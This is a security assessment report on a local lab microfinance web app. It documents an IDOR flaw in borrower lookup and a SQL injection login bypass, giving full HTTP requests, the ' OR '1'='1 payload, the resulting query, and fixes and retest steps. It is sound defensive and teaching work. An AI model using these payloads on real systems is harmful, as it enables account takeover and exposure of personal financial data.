### Authorisation and Input Handling Assessment

**Project:** Microfinance Platform Security Assessment
**Assessment type:** Authorisation (IDOR) and input handling (SQL injection)
**Target:** Fictional microfinance application running in the local test environment
**Testing tool:** Burp Suite Community Edition
**Evidence folder:** evidence/Task4/

### 1. Scope and approach

Testing was limited to the fictional application in the local test environment, using two test accounts (admin and testuser) created for this assessment. The assessment checked whether one authenticated account could access another account's borrower data (IDOR), and whether the login form's handling of user input allowed SQL injection.

No real customer accounts or production systems were tested.

### 2. Summary

The assessment confirmed two findings:

The application's borrower-lookup endpoint does not verify that the logged-in account is authorized to view the requested borrower record, allowing one account to view another account's data (IDOR).
The login form builds its database query by concatenating user input directly into the SQL statement, allowing authentication to be bypassed with a crafted payload (SQL injection).

### 3. Findings

### Finding 1 — Insecure Direct Object Reference (IDOR) in borrower lookup

**Observation:** testuser was logged in and owns borrower record BR-1002. While authenticated as testuser, a request was made to /borrower/BR-1001 — a borrower ID belonging to the admin account. The server returned admin's full borrower record instead of denying access or returning an authorization error. The endpoint checks only whether a session exists, not whether the session's user is authorized to view the specific borrower ID requested.

**Impact:** Any authenticated user can view any other borrower's record by changing the borrower ID in the URL, with no need to guess or brute-force anything else. In a real deployment this would expose personal and financial data (loan amount, loan status, phone number) for every borrower to any logged-in user.

### Evidence:

Screenshot: evidence/Task4/idor-01-login-request.png
Screenshot: evidence/Task4/idor-02-testuser-profile-request.png
Screenshot: evidence/Task4/idor-03-testuser-accesses-BR1001.png

### Request — unauthorized access (testuser requesting admin's record)

```http
GET /borrower/BR-1001 HTTP/1.1
Host: 192.168.56.10
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Cookie: session=<REDACTED_SESSION_COOKIE>
Connection: keep-alive
```


### Response excerpt

```http
HTTP/1.1 200 OK
Server: nginx/1.24.0 (Ubuntu)
Date: Thu, 03 Dec 2026 09:57:12 GMT
Content-Type: text/html; charset=utf-8
Connection: keep-alive
Vary: Cookie
Content-Length: 1283

<!DOCTYPE html>
<html>
<head>
	<title>Borrower Profile</title>
	<style>
		body {
			font-family: Arial, saans-serif;
			background: #f0f2f5;
			margin: 40px;
		}
		
		.card {
			background: white;
			max-width: 600px;
			margin: auto;
			padding: 30px;
			border-radius: 10px;
			box-shadow: 0 0 10px #ccc;
		}
		
		h1 {
			color: #245c45;
		}

		table {
			width: 100%;
			border-collapse: collapse;
		}

		td {
			padding: 12px;
			border-bottom: 1px solid #ddd;
		}

		.label {
			font-weight: bold;
		}

		a {
			display: inline-block;
			margin-top: 20px;
			background: #245c45;
			color: white;
			padding: 10px 20px;
			text-decoration: none;
			border-radius: 5px;
		}
	</style>
</head>


<body>
	<div class="card">
		<h1>Borrower Profile</h1>
		<p> Mircofinance Management Portal</p>

		<table>
			<tr>
				<td class="label">Borrower Name</td>
				<td>Ali Ahmed</td>
			</tr>
			<tr>
				<td class="label">Borrower ID</td>
				<td>BR-1001</td>
			</tr>
			<tr>
				<td class="label">Loan Amount</td>
				<td>PKR 50,000</td>
			</tr>
			<tr>
				<td class="label">Loan Status</td>
				<td>Active</td>
			</tr>
			<tr>
				<td class="label">Phone</td>
				<td>0300-0000000</td>
			</tr>
		</table>

		<a href="/logout">Logout</a>
	</div>
</body>
</html>
```

### Baseline — authorized access (testuser requesting their own record via /profile)

```http
GET /profile HTTP/1.1
Host: 192.168.56.10
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.56.10/
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Cookie: session=<REDACTED_SESSION_COOKIE>
Connection: keep-alive
```


```http
HTTP/1.1 200 OK
Server: nginx/1.24.0 (Ubuntu)
Date: Thu, 03 Dec 2026 09:56:30 GMT
Content-Type: text/html; charset=utf-8
Connection: keep-alive
Vary: Cookie
Content-Length: 1286

<!DOCTYPE html>
<html>
<head>
	<title>Borrower Profile</title>
	<style>
		body {
			font-family: Arial, saans-serif;
			background: #f0f2f5;
			margin: 40px;
		}
		
		.card {
			background: white;
			max-width: 600px;
			margin: auto;
			padding: 30px;
			border-radius: 10px;
			box-shadow: 0 0 10px #ccc;
		}
		
		h1 {
			color: #245c45;
		}

		table {
			width: 100%;
			border-collapse: collapse;
		}

		td {
			padding: 12px;
			border-bottom: 1px solid #ddd;
		}

		.label {
			font-weight: bold;
		}

		a {
			display: inline-block;
			margin-top: 20px;
			background: #245c45;
			color: white;
			padding: 10px 20px;
			text-decoration: none;
			border-radius: 5px;
		}
	</style>
</head>


<body>
	<div class="card">
		<h1>Borrower Profile</h1>
		<p> Mircofinance Management Portal</p>

		<table>
			<tr>
				<td class="label">Borrower Name</td>
				<td>Hameed Ahsan</td>
			</tr>
			<tr>
				<td class="label">Borrower ID</td>
				<td>BR-1002</td>
			</tr>
			<tr>
				<td class="label">Loan Amount</td>
				<td>PKR 30,000</td>
			</tr>
			<tr>
				<td class="label">Loan Status</td>
				<td>Active</td>
			</tr>
			<tr>
				<td class="label">Phone</td>
				<td>0300-1111111</td>
			</tr>
		</table>

		<a href="/logout">Logout</a>
	</div>
</body>
</html>
```

**Recommendation:** Before returning a borrower record, verify that the requested borrower_id belongs to the account identified by the current session (e.g. look up the borrower assigned to session["logged_in"] and compare it to the requested ID). Return 403 Forbidden when they don't match, instead of returning the record. Apply this check to every endpoint that accepts an object ID from the client.

### Finding 2 — SQL Injection in login authentication

**Observation:** The login route (POST /) builds its database query by concatenating the submitted username and password values directly into a SQL string, instead of using parameterized queries. Submitting a correct username with the payload ' OR '1'='1 in place of the password caused the server to return a 302 redirect to /profile — the same response as a successful login — without a valid password.

A baseline request using the correct username and an incorrect, non-payload password was sent first and did not redirect to /profile, confirming the contrast between normal failed authentication and the SQL injection bypass.

**Impact:** An attacker who knows or guesses a valid username can log into that account without knowing the password, by injecting SQL logic that forces the WHERE clause to always evaluate true. In a real deployment this would allow full account takeover for any user, including administrative accounts, without any credential theft.

### Evidence:

Screenshot: evidence/Task4/sqli-01-baseline-failed-login-normal.png
Screenshot: evidence/Task4/sqli-02-confirmed-login-bypass.png

### Baseline request — incorrect password, normal login flow

```http
POST / HTTP/1.1
Host: 192.168.56.10
Content-Length: 32
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Origin: http://192.168.56.10
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.56.10/
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Cookie: session=<REDACTED_SESSION_COOKIE>
Connection: keep-alive

username=admin&password=wrong123
```

Response: did not redirect to /profile (login rejected).

### Payload request — SQL injection in the password field

```http
POST / HTTP/1.1
Host: 192.168.56.10
Content-Length: 35
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Origin: http://192.168.56.10
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://192.168.56.10/
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Cookie: session=<REDACTED_SESSION_COOKIE>
Connection: keep-alive

username=admin&password=' OR '1'='1
```

Response:

```http
HTTP/1.1 302 FOUND
Server: nginx/1.24.0 (Ubuntu)
Date: Thu, 03 Dec 2026 10:40:10 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 203
Connection: keep-alive
Location: /profile
Vary: Cookie
Set-Cookie: session=<REDACTED_SESSION_COOKIE>; HttpOnly; Path=/

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/profile">/profile</a>. If not, click the link.

```

The injected payload turned the server-side query into the equivalent of:

```sql
SELECT * FROM users WHERE username = 'admin' AND password = '' OR '1'='1'
```

'1'='1' is always true, so the query returns a matching row regardless of the real password, and the application treats this as a successful login.

Recommendation: Replace string concatenation with parameterized queries, e.g.:

```python
cursor.execute("SELECT * FROM users WHERE username = ? AND password = ?", (username, password))
```

This ensures user input is always treated as data, never as part of the SQL command. Additionally, store password hashes (e.g. with werkzeug.security.generate_password_hash) instead of plaintext passwords, so even a database compromise would not directly expose credentials.

### 4. Remediation and retesting
1. Add an ownership check to the borrower-lookup endpoint so a session can only retrieve the borrower record assigned to it.
2. Replace the concatenated SQL query in the login route with a parameterized query.
3. Hash stored passwords instead of keeping them in plaintext.
4. Retest IDOR by logging in as testuser and requesting /borrower/BR-1001; the expected result is a 403 response or redirect, not admin's data.
5. Retest SQL injection by submitting ' OR '1'='1 as the password; the expected result is a failed login, identical to submitting any other incorrect password.
6. Capture fresh Burp evidence after any code changes.

### 5. Limitations

This assessment was performed against a local test application built specifically to demonstrate these vulnerability classes. The findings reflect the behavior observed during testing and do not establish the security of any production deployment.

### 6. Evidence index
| Evidence file	| Description |
| `idor-01-login-request.png`	| Login request/response for the testuser test account |
| `idor-02-testuser-profile-request.png` |	testuser's session correctly retrieving its own record via /profile |
| `idor-03-testuser-accesses-BR1001.png` |	testuser's session retrieving admin's borrower record via /borrower/BR-1001 |
|  `sqli-01-baseline-failed-login-normal.png` |	Normal failed login with an incorrect (non-payload) password |
| `sqli-02-confirmed-login-bypass.png` |	Login bypass using ' OR '1'='1 as the password, returning a 302 redirect to /profile |
